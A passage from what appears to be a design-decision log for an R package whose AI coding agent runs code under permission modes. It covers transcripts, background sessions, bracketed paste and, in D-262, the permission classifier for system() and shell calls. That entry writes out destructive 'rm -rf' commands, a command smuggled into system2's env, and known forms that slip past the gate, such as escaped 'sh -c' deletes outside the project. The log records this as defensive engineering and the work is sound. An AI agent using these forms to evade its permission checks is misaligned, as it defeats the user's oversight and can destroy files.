  srcref, so they hold none of the document's lines or parse data, as the agent's run makes them;
  such a function prints its deparsed code, and a traceback through them names no document line,
  as under `Rscript`. A function that wraps `peter()` keeps its srcref, so its calls are still
  nested in the document. Formerly every expression ran as under `source(keep.source = TRUE)`.
- Contract-visible: `?gptr_source` (no longer "like `source()` with `keep.source = TRUE`").
- Tests: test-doc-replay.R "a replayed block makes its objects without the document's srcrefs
  (FIX-24)". Evidence: progress/fixes.md FIX-24.

## D-258 - FIX-25 gptr_export() exports a console transcript (2026-10-26)
- Rule: `gptr_export()` admits a Peter-only pipeline that starts from a session handle an earlier
  Peter statement of the document assigned: `s_<hex> |> peter("...")` after
  `s_<hex> = peter("...")`, the later turns of a console transcript (IC-49), or the same layout in
  a script. Formerly it was refused as "mixed or non-literal Peter expressions", so a console
  transcript exported only while each session had one turn. A pipeline from any other name (a data
  object piped in) stays refused. The raw format comments the statement and keeps its recorded R,
  the Peter format keeps it active, as for every admitted call.
- Contract-visible: `?gptr_export` details; vignette("script-as-history"), which named this
  pipeline as refused. 03 and 04 do not list the calls an export admits.
- Tests: test-doc-export.R "a console transcript exports like a script, its later turns piping the
  handle" and the refusal list of "raw export refuses ambiguous calls and unresolved session
  semantics". Evidence: progress/fixes.md FIX-25.

## D-261 - FIX-21 Live bg-1 and plan-execute paths (2026-10-26)
- Rule (waiting sessions): only `gptr_wait()` of a waiting background session continues it
  (`bg_continue()` resumes it before the wait pumps, `bg_resume()` superseding the ask); the
  background sweep never resumes one, so another `peter()` call or a console turn leaves it
  waiting. Formerly any blocking pump resumed it: live, a console turn ended before the resumed run
  asked, which then parked again at R's prompt, its console note and model request sent twice. The
  park notice says `gptr_wait(gptr_last()) continues it.`, and the console's notice of waiting
  sessions ends `!!gptr::gptr_wait(session) asks`. Amends D-252's resume point.
- Rule (recording): the resumed run keeps the document site of the call that started the session
  (`bg_run_opts()` keeps `doc`; P21 Task 3 left it out), so its end writes that call's block; a
  console transcript adds it as `s_<id> |> peter("<prompt>")` after the parked run's
  `## Run: aborted` block. Formerly the work done after the approval was in no document, and a
  script re-sourced asked the model again.
- Rule (/exit): `/exit` names `gptr_wait(gptr_last())` for a running background session only when
  it is the console's own, which `/exit` returns; for another one the row ends with
  `gptr_jobs() lists it`. Formerly the hint named the console's session for any of them.
- Rule (plan execute): an execute choice of the plan menu sets the session's mode and marks the
  plan used, and queues nothing; its notice asks for `Go ahead.` as the next prompt (at R's prompt
  `gptr_last() |> peter("Go ahead.")`), a turn of its own that the document records and that
  carries the new `<mode>`. Formerly it queued "Go ahead with the plan above." and named
  `gptr_wait(gptr_last())`: live, that run was in no transcript ("This turn starts from queued
  input ..."), the chat sent the hint as a prompt unless typed as `!` code, and a go-ahead the
  person typed ran the queued one after it, one more request. Amends sessions-12 and sessions-13.
- Contract-visible: 04 sections 7.21, 15.5 IC-57 and 15.10 (the console's notices, `/exit`); 03
  sections 6.2 and 6.8.5; `?gptr-background`, `?peter` (`mode`),
  vignette("teams-and-background").
- Tests: test-agent-background.R "only gptr_wait() continues a waiting session; another call
  leaves it waiting", "an ask at an idle tick parks the run as waiting until gptr_wait()", "the
  run a parked session resumes records the block of the call that started it", "bg_run_opts()
  keeps the options a resumed run needs, never a frame or a snapshot";
  test-console-repl.R "background sessions that wait for approval are announced once (IC-57)";
  test-console-commands.R "/exit, /quit and /q end the REPL"; test-perm-plan.R "the execute menu
  follows the plan run: mode, tools, nothing queued (6.8.5)", "the call the go-ahead notice names
  runs the whole plan", "the go-ahead the person sends runs the plan once, in the mode the menu
  chose".
  Evidence: progress/fixes.md FIX-21.

## D-262 - FIX-27 Auto and yolo refuse a system() command the code computes (2026-10-26)
- Rule: in auto and yolo the `mode` policy denies a `system()`, `system2()`, `shell()` or
  `shell.exec()` call whose command (`system2()`'s `args` too, `shell.exec()`'s file) the classifier
  cannot fold to literals: a `dynamic` row of these functions whose call text is no `<fn>(): `
  reading of a command (`perm_computed_cmd()`). The code is not evaluated; the model reads "system()
  with a computed command is refused in auto mode: the permission rules cannot read it. Run the
  command with peter$sh(), which checks it against them when it runs" (the function and the mode
  named), and `peter$sh()` meets the deny and ask rules with its command when it runs (D-251
  nested-1). `system2()` with computed `args` counts as computed (`system2("git", c("log", n))`). A
  literal command is read and gated as before, table readings included: `system("ls | xargs rm")`,
  `system('eval $X')` and `system(paste("rm", "-rf", "build"))` (an inline fold, so `r(sh:rm *)`
  denies it) keep their rows and decisions. Plan, manual and edits are unchanged (deny, ask, ask).
  Status 2026-10-27: the reason is shortened by D-267 ("<fn>() with a computed command is refused
  in <mode> mode; use peter$sh()"). Status 2026-10-27 (review round 3): `peter$sh()`'s own level
  reads its command as run in its `wd`, a `cd` before it (`bridge_risk_sh()`; an argv is quoted
  into one line), so `peter$sh(c("rm", "-rf", "build"), wd = <outside>)` is level 4 and asks in
  auto and yolo. Formerly it was level 3, the command read in the project, and ran without a
  question (also on `13a917ff`). `peter$bg()` takes no `wd`. Status 2026-10-27 (review round 4): the
  directories a line moves to (each `cd` target, the `wd`) also place the code a shell or Python
  runs there (`sh -c`, `python3 -c`) and the literal scan, so
  `peter$sh(c("sh", "-c", "rm -f f"), wd = <outside>)` is level 4 (formerly 3, the code read in the
  project, and run in auto and yolo); a `cd` target is read as `git -C`'s directory is, so
  `peter$sh("ls", wd = <outside>)` is level 1 and manual asks (formerly 0); a drive-relative path
  (`D:x`) is `outside` on every OS (`is_drive_rel()`; formerly joined to the project, level 3), and
  sh's reading of a line with a backslash places a word that starts with a drive letter as relative,
  as sh does; and `setwd()`, `withr::local_dir()` and `withr::with_dir()` to a directory outside the
  project and `tempdir()`, or to one the code computes, are a level-4 `session` row (formerly level
  2, after which a relative delete outside the project ran in auto and yolo, and with an unpinned
  root the outside folder became the project; also on `13a917ff`). Not followed, and named in
  `?gptr_security`: the working directory changed in other ways (`usethis::local_project()`), the
  code another interpreter runs (`Rscript -e`, `perl -e`) and a path the shell computes (`rm "$f"`,
  `xargs rm`), all level 3. A literal `wd` of `processx::run()` is read the same way
  (`cmd_in_wd()`). Status 2026-10-27 (the fixes' verifier): so is a `wd` held by a name the code
  assigns, in each directory the name may hold; a `wd` the code computes is read as the project, as
  `?gptr_security` now says. Status 2026-10-27 (the merge of review round 4, the fixes' verifier's
  finding 1): a literal code word handed to `sh -c` or `bash -c` with its spaces escaped by a
  backslash or written `$IFS` (`sh -c rm\ -f\ <file>`) is not read, so auto and yolo delete a file
  outside the project with no question, as on `0aa55320` and `13a917ff`: the tokenizer splits the
  word at the escaped space and sh's second reading drops the escapes, so the code is `rm` alone, a
  level-3 row (`eval rm\ -f\ <file>` is 4). A fix needs a tokenizer of its own that reads escapes as
  sh does inside and outside quotes without breaking Windows `C:\x` paths, which the two readings
  exist for; `?gptr_security` and 03 section 6.8.1 now name it among what is not followed.
- Rule (allow): only an `r(fn:NAME,...)` (or `*(fn:...)`) allow rule lifts the refusal, matched
  against the refused rows alone and covering all of them, as only `r(secret:NAME)` lifts the secret
  guard: `r(fn:system)` lets `system(cmd); write.csv(x, "out.csv")` run in auto, while `r`,
  `r(level<=3)`, `r(category:dynamic)` and `r(sh:*)` do not lift it, so a rule kept for manual mode
  does not switch the refusal off. `rule_suggest()` offers no `[a]lways` rule for dynamic code and
  an untrusted project contributes no allow rules (IC-52), so only a rule a person writes allows
  such a call; it then runs unchecked by `sh:` rules. Deny and ask rules are unchanged.
- Rule (shell.exec): `shell.exec()` of a file the code computes is one `dynamic` level-3 row,
  `shell.exec(f) (a file the code computes)`, also through `lapply(fs, shell.exec)`; a literal file
  keeps the table's level-3 `process` row. Formerly every `shell.exec()` was that `process` row.
  risk-functions.csv's `shell.exec` note said that literal commands are classified with the command
  table, which never held (`shell.exec` is no code argument); it now says that a file the code
  computes is dynamic.
- Formerly `cmd = paste("rm", "-rf", "build"); system(cmd)` ran in auto and yolo despite a deny
  `r(sh:rm *)` (D-251 Open nested-1, FIX-18, issue #87).
- Chosen over option 1 (maintainer, 2026-10-26), which binds run-time wrappers of `system()` and
  `system2()` in the evaluation environment to check the command string when it runs. Option 2 is
  simpler: one predicate in the gate, no wrappers and no run-time reparse of a command string. It
  changes no evaluation: `R/eval-core.R` is untouched and nothing masks base functions in the user's
  environment, often the global environment, so no copy-safety or `.GlobalEnv` question arises. It
  is the same on every OS: one table-driven rule, with no Windows-only wrappers for `shell()` and
  `shell.exec()` and no mirroring of how each OS's `system()` hands a string to a shell. It is
  wider: it also covers `base::system(cmd)` and `do.call(system, list(cmd))`, which wrappers bound
  by name miss. And it keeps one checked route, `peter$sh()` (nested-1).
- Not covered (Open): a function reached by a computed name (`get("system")(cmd)` is only a
  `<computed>` row); `eval(parse(text = ))`, `source()`, package code that calls `system()`,
  `peter$knit` R chunks and `peter$script`; `pipe(cmd)`, `processx::run(cmd)` and
  `data.table::fread(cmd = x)`, which give the same `dynamic` row (widening is one word in the
  function vector, the maintainer's call); `system2()`'s `env`, pasted unquoted into the Unix
  command line and never read (`system2("ls", env = "A=1; rm -rf build;")` is level 0), a separate
  issue; in manual mode an allow `r(level<=3)` still lets a computed `system()` run without asking,
  past a deny `sh:` rule (as before). Status 2026-10-27: `env` is read since D-267 (FIX-32).
  Status 2026-10-27 (review round 2): `?gptr_security` and 03 section 6.8.1 also name what a shell
  reads when it runs, which neither the rules nor the refusal read: its standard input
  (`system("sh", input = cmd)`, `peter$sh("sh", input = cmd)`, `printf '...' | sh`), variables it
  expands (`sh -c "$X"`, `eval $X`) and a script file; and a function passed as a value
  (`g(system)`, `for (f in list(system)) f(cmd)`, `baseenv()$system(cmd)`). A reading of `input`
  alone would leave the other ways open. Status 2026-10-27 (review round 3): the page names a
  function reached through a list or an environment or handed to a function of your own, as
  `lapply(cmd, system)`, `Map(system, cmd)` and `do.call(system, list(cmd))` are refused.
- Accepted false refusals, each costing one round trip to `peter$sh()` or an `r(fn:)` rule:
  `cmd = "ls"; system(cmd)` (names are not followed for code arguments),
  `system2("git", c("log", n))`, `system2("ls", character())`, `do.call(system, list("ls"))`, a
  function defined but not called (`f = function(x) system(x)`), and a literal unmodelled command
  inside the user's own helper (the row `via g(): system(): xargs rm`), which is no `<fn>(): `
  reading. Status 2026-10-27: since D-267's review round such a row is read as the same command
  written in the call is (the rules drop the `via g(): ` labels), so it is no longer refused.
- Contract-visible: 03 sections 6.8.1, 6.8.2 and 6.8.4; 04 sections 7.11 (`builtin_permissions`),
  9.4 (the `sh` member's risk, review round 3) and 15.9 IC-78; `?gptr_security`,
  `?gptr_permissions`, `?gptr_risk`; vignette("execution-model"); NEWS; risk-functions.csv's
  `shell.exec` note. Review round 4: 03 section 6.8.1 (its levels 1 and 4 and the placing of paths),
  04 sections 7.1 (`path_class()`), 9.4 (the `sh` row) and 15.9 IC-78; `?gptr_security`;
  risk-functions.csv's `setwd` row and the two `withr` rows.
- Tests: test-perm-gate.R "auto and yolo refuse system() with a computed command; peter$sh() meets
  the rules", "only auto and yolo refuse a computed command; a literal one is gated as before";
  test-perm-classify.R "shell.exec() of a file the code computes is a dynamic row (D-262)"; review
  round 3: test-perm-gate.R "a peter$sh() command is read as run in its wd (review round 3)"; review
  round 4: test-perm-gate.R "code a shell or Python runs is read in the directory the line moved to
  (round 4)", "setwd() out of the project asks in auto and yolo (review round 4)";
  test-perm-classify.R "a drive-relative path is outside the project on every OS (review round 4)",
  "a command run in a directory outside the project reads it (review round 4)", "moving R's working
  directory out of the project is level 4 (review round 4)", "a Windows wd is placed as Windows
  places it, on every OS (review round 4)", "processx::run()'s wd is read as peter$sh()'s (review
  round 4)". Evidence: progress/fixes.md FIX-27.
- Status 2026-10-28 (review round 5): the code that `cmd /c`, `/k` or `/r` and `pwsh` or
  `powershell` `-c` or `-Command` run is every word after the option, in any letter case, and is
  read whole (formerly its first word, so `cmd /c del <outside file>` was level 3, run in auto and
  yolo); `env -C DIR` and `env --chdir=DIR` are read as a `cd`, as `git -C` is (formerly level 3);
  `callr::run()`, which is `processx::run()`, and `sys::exec_wait()`, `sys::exec_internal()` and
  `sys::exec_background()` read a literal command as `processx::run()` does (formerly level 1
  `unlisted`); `eval()`, `rlang::eval_bare()` and `rlang::eval_tidy()` of `quote(x)` read `x`, as
  `evalq()` does (formerly quoted, so `eval(quote(setwd(<outside>)))` was 3); `xfun::in_dir()`
  joins the `with_dir` rows; and a link `file.symlink()`, `file.link()` or `Sys.junction()` makes
  to a path outside the project is a level-4 `file_delete` row, as `ln`'s source is (formerly 2,
  so a relative delete through it in the same call ran in auto). R's working directory is held as
  a name's paths are (D-211): from `getwd()` when the code is read, moved by `setwd()` and
  `withr::local_dir()`, one the code computes in or after `withr::with_dir()` and `xfun::in_dir()`
  and after a move in a branch or a function body; `getwd()` reads it and `setwd()` returns the
  one before. So `owd = setwd("data"); ...; setwd(owd)` and `setwd(file.path(getwd(), "data"))`
  are level 2 again (round 4 made them 4, a directory the code computes, which asked in auto and
  yolo and stopped Rscript and knitr runs), and `setwd(<unknown object>)` stays 4. Not followed,
  named in `?gptr_security` and 03 section 6.8.1, each level 3 or lower: the command of
  `processx::process$new()`, `get("setwd")` and the `wd` of `callr::r()`. Both now state the class
  every form they name as not read belongs to: code that builds a call, a name, a path or a
  command at run time, or reaches a function by another name, is read only as far as the
  classifier sees. The yolo notice and NEWS name moving the working directory out of the project.
  Tests: test-risk-forms.R (review round 5). Evidence: progress/fixes.md FIX-27.
- Status 2026-10-28 (review round 5 verification): `env -C` and `git -C` read `~` and `$HOME` as
  the home directory, as a `cd` does, through helpers the `cd` reading shares (formerly placed in
  the project, so `env -C ~/other rm -f x` was level 3 where `cd ~/other && rm -f x` is 4); a
  directory the shell computes is one the code computes for both. PowerShell's `-Command` and
  `-EncodedCommand` are read in any abbreviation, after `-` or `/` (formerly `pwsh -Comm` was level
  3 `process`); `eval(base::quote(x))` reads `x`; and `fs::link_create()` writes `new_path` and
  its source is read as `file.symlink()`'s, so a link to a path outside the project is level 4.
  Still not read, each level 3 or lower: `env` with `-C` in a cluster of short options or an
  abbreviated `--chdir`. Tests: test-risk-forms.R (review round 5). Evidence: progress/fixes.md
  FIX-27.
- Status 2026-10-28 (review round 5, the merge): `getwd()` and `setwd()` are read as D-272's
  helpers are, so a call of either that the code assigns, or that the environment the code would
  run in holds as other than base R's, is one the code computes: `getwd = function() "~"` and then
  `setwd(getwd())` is level 4 (2 on the merged branches, which read it as R's working directory).
  Contract-visible: 03 section 6.8.1. Tests: test-risk-forms.R "a getwd() or setwd() the code or
  the session binds is one the code computes (merge)". Evidence: progress/fixes.md FIX-34's merge.
- Status 2026-10-28 (review round 6): `Sys.junction()`'s row names `to` again, R's formal, so on
  Windows, where the function exists, a junction written to a control path is level 4 `control`
  (round 5's `link` named no formal, which left it 2 there); `sys::exec_wait()`'s and
  `sys::exec_background()`'s `std_out` and `std_err` are files they write, read as
  `processx::run()`'s `stdout` is (formerly 0 for an output file outside the project). Not read,
  each level 3, and now named in `?gptr_security` and 03 section 6.8.1: `env` with `-C` among
  other short options or as an abbreviated `--chdir`, `pwsh -CommandWithArgs` and `-cwa`, and
  `os.environ.update()` of a mapping whose names are not plain string literals. Both pages also
  say that a form they name as not read is code built or reached at run time, code in a file or
  a package, code another interpreter runs, or a call or argument the classifier has no rule for
  (round 5 named only the first kind). Contract-visible: 03 section 6.8.1; `?gptr_security`.
  Tests: test-risk-forms.R "Sys.junction() writes its `to`, with R's formals or as written, on
  any host (round 6)", "sys::exec_*()'s std_out and std_err are files it writes, as processx's
  (round 6)". Evidence: progress/fixes.md FIX-27.
- Status 2026-10-28 (review round 6 verification): a function written as sys's `std_out` or
  `std_err` is a callback, not a file it writes (round 6 read it as a level 2 file write, which
  manual and edits asked); its code is read as any function's, and a name there stays a file the
  code computes, level 2. Tests: test-risk-forms.R "sys::exec_*()'s std_out and std_err are files
  it writes, as processx's (round 6)". Evidence: progress/fixes.md FIX-27.
- Status 2026-10-28 (review round 6, the gate writer): after the code has moved R, a relative
  directory given to `setwd()`, `withr::local_dir()`, `withr::with_dir()` or `xfun::in_dir()` is
  read in each directory R may be in, one the code computes when that is (before any move in the
  project, as every relative path is), so `setwd("data"); ...; setwd("..")` is level 2 (round 4 read
  it as leaving the project, 4, which auto and yolo asked); a function body and the code of
  `local()` (given no environment) bind their own names, followed from their start as the top
  level's are (a function's other names are ones the code computes and R starts where the code
  started or has moved it to; `local()`'s start as the names around it; a name assigned with `<<-`
  there adds its values outside), so the save-and-restore idiom stays in the project in a function
  and in `local()` (4 since round 4); `withr::local_tempdir()` and `withr::local_tempfile()` are
  folded as `tempfile()` is; a `cd`, `env -C` or `git -C` directory and the `wd` of `peter$sh()` and
  `processx::run()` are ones the shell computes only when the tokenizer saw an expansion or a glob
  in the word (a quoted `out[1]` outside the project was level 3, run in auto and yolo; now 4);
  `chdir()` in Python code (`os.chdir()`, `os.fchdir()`, `contextlib.chdir()`), which moves R's
  working directory too, is a `session` row as `setwd()` is (formerly level 1); the evaluator's
  guard reads `eval(quote(x))` as `x`, as the classifier does, so `eval(quote(q()))` is refused in
  every mode (D-269; since round 5 auto asked a person to approve it at 4); `fs::file_copy()`,
  `fs::file_move()` and `fs::dir_copy()` write `new_path` (risk-functions.csv named the source, so
  with fs loaded a copy outside the project was 2); and `do.call(system, list("ls"))` is read as
  `system("ls")` (D-272's review round 6), so it is no longer an accepted false refusal. Documented,
  each level 4: the idiom with the directory saved in a branch, a loop or another call's argument,
  and `setwd(here::here())`, a directory the code computes (here's root, not gptr's).
  Contract-visible: 03 section 6.8.1, 04 sections 15.4 IC-53 item 3 and IC-78, the `eval_guard()`
  bullet; `?gptr_security`; risk-functions.csv's three fs rows. Tests: test-risk-forms.R (review
  round 6). Evidence: progress/fixes.md FIX-27.
- Amended by D-293 (F-20): `pipe()`, `processx::run()` and `data.table::fread(cmd =)` with a command
  the code computes are refused in auto and yolo too.

## D-263 - FIX-28 Bracketed paste decides a paste in a T console (2026-10-26)
- Rule (mode): a T console's call turns bracketed paste on with its character mode. `tty_modes()`
  takes the pseudo-modes `paste` and `-paste`, which write `ESC [ ? 2004 h` after stty and
  `ESC [ ? 2004 l` before it, through the console writer, so never into a tool's output. Every
  switch back to the saved modes (`tty_restore()`, also at `q()`; `tty_question(TRUE)`;
  `gptr_readline()`) turns it off first, so readline never reads with it on (GNU readline 8.1+
  toggles it around its own reads; CRAN macOS R's readline 5.2 and libedit would insert the
  markers). The isig switches leave it on, so a paste made during in-process R code arrives marked;
  as GNU readline 8.1+ turns it off when a read ends, the end of an evaluation that turned isig on
  turns it on again once its capture is lifted (`eval_restore()`), and `tty_modes()` runs no stty
  for the pseudo-modes alone. D consoles, L consoles (Windows, RStudio, Positron, radian, R.app),
  Jupyter and pipes never get it.
- Rule (composer): `console_compose()` drops the markers and keeps the newlines between them in
  the draft, leading blank lines dropped. `state$bracket` keeps a paste open across reads; a
  sequence cut inside it is held however late, as is a marker's start (`ESC [`, `ESC [ 2`,
  `ESC [ 2 0`, `ESC [ 2 0 0`, `ESC [ 2 0 1`) while the reads after it may still complete it; once
  none can follow, its Esc is the Esc key, dropped, and the rest is typed. Readline's read at the
  prompt empties the composer, so a paste left open ends with its run. A Tab or Up inside a paste
  never acts. In a batch with markers the text before them is typed, and a newline after a
  paste's end in that batch stays in the draft too (review round 1 of FIX-28), so pasted text that
  holds an end marker, which a terminal that does not filter pastes passes on, sends nothing: only
  Enter in a later batch sends, and an Enter read with a paste is a newline of the draft. Formerly
  the text after such a marker was typed, so its newline sent it, a `!` line as direct R at the
  next prompt. A Ctrl-C byte inside a paste is pasted text (`console_keys()`), not the key that
  pauses the run and leaves the bytes after it to answer the menu. The timing rule (IC-76, CI-94)
  stays for batches without markers. Status 2026-10-27 (review round 3): a batch whose first
  marker is an end marker, read while no paste is open, is pasted up to it, as it ends a paste
  whose text ended it early in an earlier batch or whose start another reader took; and a batch
  holding a marker, or read while a paste is open, holds no Ctrl-C key (`console_keys()` drops
  every Ctrl-C byte in it). Formerly the Ctrl-C after an early end marker in one paste paused the
  run and the bytes after it answered the menu (`f`, then a `!` line run with no Enter; seen live
  in tmux), and the rest of a paste read after a read that ended at such a marker sent at its
  newline.
- Rule (live row): a terminal mode's control alone (`ESC [ ? <n> h` or `l`) leaves the live row as
  it is.
- Windows: unchanged. No composer reads keys there (IC-76 scope: processx cannot poll a console
  handle, and `console_class()` is "L"), gptr never writes the mode, Rterm and Rgui never enable
  it, and Windows Terminal brackets only for an application that did, so no marker reaches R and
  neither the markers nor the timing apply. The composer's rules are pure R; their tests run on
  every OS, the pty tests skip on Windows.
- Formerly: a read more than about 145 ms late (a CPU-starved session, or keys piled up during an
  in-process tool) split a paste, its head sent at once as a steer and its last line left as the
  draft; a paste ending in a newline was sent at once; short pastes on a late beat were at the
  limit of what timing can tell from typing. Esc then Tab, or a cut sequence then Up, in one read
  made `console_compose()` feed the held sequence to itself until the stack overflowed, and the
  reactor dropped the typing task for the rest of the call; the key now acts. Before FIX-28's
  refinements an opening marker cut at two or more reads' ends leaked into the draft when a read
  that left it cut came more than 50 ms after its first cut, and once in-process code read through
  GNU readline 8.1+ the mode was off for the rest of the call.
- Limits: other control bytes inside a paste act as typed (DEL, Ctrl-U and Ctrl-W edit the draft;
  xterm, kitty, VTE and Windows Terminal filter them). A paste split across reads right after an
  end marker its text holds, and again before its own end marker, sends at a newline of the read
  between (since review round 3 only then; a split needs 50 ms without input), and a message sent
  there that starts with `!` or `/` is a follow-up, so it runs as R or as a command at the next
  prompt with no Enter (review round 6). A Ctrl-C typed in the same batch as a paste is dropped. A
  paste whose end marker another reader takes (a question asked mid-paste) stays open, so Enter
  only adds lines for the rest of its run and at the prompt's editor, until an abort (since review
  round 6 a Ctrl-C read more than 2 s after the paste's last read pauses the run, and the pause
  menu aborts it) or a hand-over to readline (Ctrl-C there) empties
  the composer. After a lone Esc a typed `[`, `[2`, `[20`, `[200` or `[201` waits for the next key,
  as it may start a marker, and is lost where readline reads before one (the run ended with no
  draft, or Ctrl-C or a cursor key handed the prompt's draft over). A paste bracketed just before a
  hand-over's `ESC [ ? 2004 l` reaches readline with its markers. R code or a process that a tool
  runs and that reads the terminal gets the markers. A read through GNU readline 8.1+ turns the mode
  off as it ends: one by code an r call evaluates until the outermost r call returns (a sub-agent
  run from r code waits for it), one by other code during the call (a `gptr_tool()` function, a
  hook) until the call next sets its modes (an r call's end, a question's answer); a paste made
  meanwhile is decided by timing. A kill or a crash leaves the mode on (zsh, fish and bash 5.1+
  reset it at their prompts, as does `reset`). The key loop is quadratic in a paste's size, as
  before. Status 2026-10-27 (review round 4): a batch read right after one that holds a marker or
  is read while a paste is open, with no empty read between (`rd$compose$pasted`), holds no Ctrl-C
  key either, so a Ctrl-C byte in that read between is pasted text; formerly it paused the run and
  the bytes after it answered the pause menu (`f`, then a `!` line run with no Enter). Where the
  reader read nothing between the marker's read and the next (a pause of more than about 0.1 s)
  that byte is still the key, and the bytes after it answer the menu. An empty read ends the
  chain, so a Ctrl-C typed after a pause is the key; one typed within about 0.1 s of a paste's end
  is dropped, as one typed in the same batch already was. 04 sections 7.1 (`tty_call()`), 15.9
  (IC-76's Limits) and 15.10 (IC-76, typing while the agent works) say so. Status 2026-10-27
  (round 4 verification): only a batch on the polling beat (at most 0.2 s after the read before
  it) carries the drop, so a Ctrl-C read later, as after a reactor an in-process tool held, is the
  key; formerly the chain held until an empty read, however late. Status 2026-10-28 (review round
  6): an open paste holds no Ctrl-C key only until 2 s after its last read (`console_paste_open()`),
  so in a paste whose end marker a question took a Ctrl-C read later is the key again, and the
  bytes after it in its read answer the pause menu; formerly every Ctrl-C byte was dropped while
  the paste was open, however late, so the rest of the run could be neither paused nor stopped
  (SC-1, a regression of FIX-28). A Ctrl-C byte in the rest of a paste that reaches the reader more
  than 2 s after the paste's last read (a terminal that stalls mid-paste, or a reactor held that
  long) is the key too, as it is after a paste's end since round 4's verification. At the prompt's
  editor a Ctrl-C byte or a cursor key (Ctrl-A, Ctrl-E, Left, Right, Home, End) inside a paste, in
  the same window, is text the composer drops (`console_unpasted()` blanks the pasted keys, so the
  editor's search sees only the others); formerly it handed the draft over and the rest of the
  paste was lost (SC-3). 04 sections 7.1 (`tty_call()`), 15.9 (IC-76's Limits) and 15.10 (IC-76,
  typing while the agent works, the idle editor) say so.
- Amends IC-76 (04 section 15.10, the composer and typing) and D-243, whose steering review rejected
  bracketed paste for the terminal state it adds to every mode switch and question; that state stays
  in `tty_modes()`'s pseudo-modes.
- Contract-visible: 04 sections 7.1 (`tty_modes()`, `tty_call()`), 15.10 (IC-76 and its Limits,
  the composer, typing while the agent works, the live row's writes); 03 "Typing during an
  answer".
- Tests: test-console-input.R "a bracketed paste is text: its newlines stay and its keys do not
  act (D-263)", "a bracketed paste spans reads; its end marker is held however late (D-263)", "a
  marker cut at a read's end joins its rest however late (D-263)", "Esc then Tab, or a cut sequence
  then Up, in one read is the key (FIX-28)", "a bracketed paste at the prompt's editor stays in the
  draft until Enter (D-263)", "readline's read at the prompt starts the composer afresh (FIX-28)";
  test-console-typing.R "tty_modes() turns bracketed paste on after stty and off before it (D-263)",
  "a bracketed paste stays one draft however late its reads (FIX-28, D-263)", "a terminal: a paste
  during an r call is one draft; no marker shows (FIX-28)". Amended for the mode's place in the stty
  logs, the new state field and the live row's writes: test-console-input.R "an escape sequence cut
  short is held for 50 ms, then dropped", "a console write clears the live row and redraws it after
  its whole lines (D-243)" and the three idle editor blocks; test-console-typing.R "a T console's
  call reads keys in character mode; its modes return after it (D-243)", "a terminal call's modes
  return after an interrupt, also one while stty sets them", "a question during a terminal call
  reads with the saved modes, then the call's", "a terminal call's question reads in the saved modes
  from before its rows (review)" and "in-process R code runs with isig on, so Ctrl-C interrupts it
  (review)"; `local_pty_r()` gains `raw` and `paste()`, a terminal that brackets pastes while the
  child's last toggle turned the mode on. FIX-28's refinements: test-console-typing.R "after
  in-process R code the toggle reaches the console, never the result (FIX-28)" and "a terminal:
  after r code reads through readline a paste is one draft (FIX-28)"; amended: test-console-input.R
  "a marker cut at a read's end joins its rest however late (D-263)" (a cut at every byte, the
  probe, typed keys after a late start) and "an escape sequence cut short is held for 50 ms, then
  dropped" (a late rest typed), test-console-typing.R "in-process R code runs with isig on, so
  Ctrl-C interrupts it (review)" (`paste` after `-isig`) and "tty_modes() turns bracketed paste on
  after stty and off before it (D-263)" (no stty for the pseudo-modes alone). Review round 1:
  test-console-input.R "pasted text holding an end marker cannot send what follows it (review round
  1)"; test-console-typing.R "a Ctrl-C byte inside a bracketed paste is pasted text, not the key
  (review round 1)"; amended: test-console-input.R "a bracketed paste is text: its newlines stay and
  its keys do not act (D-263)" (an Enter read with a paste stays in the draft). Review round 3:
  test-console-input.R "a lone end marker ends a paste: the text before it is pasted (review round
  3)"; test-console-typing.R "a batch holding a paste marker holds no Ctrl-C key (review round 3)".
  Review round 4: test-console-typing.R "a read right after a paste's marker holds no Ctrl-C key
  (review round 4)", "a read off the beat after a paste's marker holds a Ctrl-C key (round 4
  verification)". Review round 6: test-console-typing.R "an open paste holds no Ctrl-C key for 2 s
  after its last read (review round 6)"; test-console-input.R "a Ctrl-C or cursor key inside a
  paste at the prompt's editor is text (review round 6)". Evidence: progress/fixes.md FIX-28.

## D-264 - FIX-29 Transcripts record what a prompt was sent with and what steps created (2026-10-26)
- Rule (`#<` lines, issue #85 R27): a console turn's block in an `.R` document opens with the
  `user_ran` and `user_files` context blocks its prompt was sent with, tags included, one `#< `
  comment line per line (an empty one `#<`): the `!code` notes and each `@file` as attached (at most
  40 lines, redacted with the `context` profile, or the one line of a binary, truncated or omitted
  file). `prompt=` still hashes only the typed text, and `source()` reads the lines as comments
  (status 2026-10-27, review round 3: the lines are split as R reads them, a lone carriage return
  ending one too, so an `@file` name holding one writes no bare line that `source()` runs). A
  call that asks again for a recorded block (`replay = "live"`, a stale or undone block) gets those
  blocks in `call$sent` from the `document` route, and the console's providers send them again as
  the same context blocks without reading the file. Formerly `gptr_source(replay = "live")` sent
  only the literal `@notes.md` text, so the re-ask was another request. A history reconstructed from
  the document puts them before the turn's prompt; a raw `gptr_export()` leaves them out and the
  Peter format keeps them (status 2026-10-27: both formats leave them out since D-268). The format
  changes in place: no version key and no reader for earlier
  transcripts (gptr 1.0 is unreleased). D-266 reads back only the run of these lines that opens a
  console turn's block.
- Rule (`created=` and switched-off lines, R29): a block header names the objects its r calls
  created (`created=`, the `created` rows of its objects fragments: what an undo removes), and a
  direct R header those the evaluator's diff reports added, also for a line that failed. After
  each rewind (`/undo`, `/redo`, `/retry`) and each line the console appends, the transcript is
  read top to bottom: each block and direct R line makes its `created=` names, on or off (an
  undone block; a line that failed or is off). A direct R line that uses (by `all.names()`) a
  name whose last maker above it is off, other than a name it created itself, gets `#~ ` before
  each line under `# direct R (no model; uses undone <names>)`, and goes back on when no such
  name is left; a notice names the lines switched. The last maker decides, not "made only by an
  undone step": a name an earlier live step made and a later off step made again was removed in
  between, so `source()` would not have it. Formerly such a line ran under `source()` and stopped
  it, as the undone turn's objects never existed there. A rewind still removes only what the turn
  created, so the person's own objects stay (status 2026-10-27: it also restores what the turn
  changed since D-268).
- Checks of the design: (a) the provider cannot rely on `call$doc` during a re-ask, which the
  route leaves `NULL` when the answer may not be recorded (no consent, an undone block under
  `"live"`); the route therefore keeps the parsed `#<` lines in a new call record binding,
  `sent`, whatever the recording decision. (b) `doc_replay_steps()` still skips `#` lines; the
  reconstruction takes the `#<` lines through `doc$sent` instead. (c) raw export drops `#<` lines,
  Peter export keeps them (both drop them since D-268). (d) the evaluator reports `added` names for
  a line that stopped at an error (a parse error ran nothing and adds none).
- Known limits: turn blocks are never switched, so a later turn that uses an object made by a line
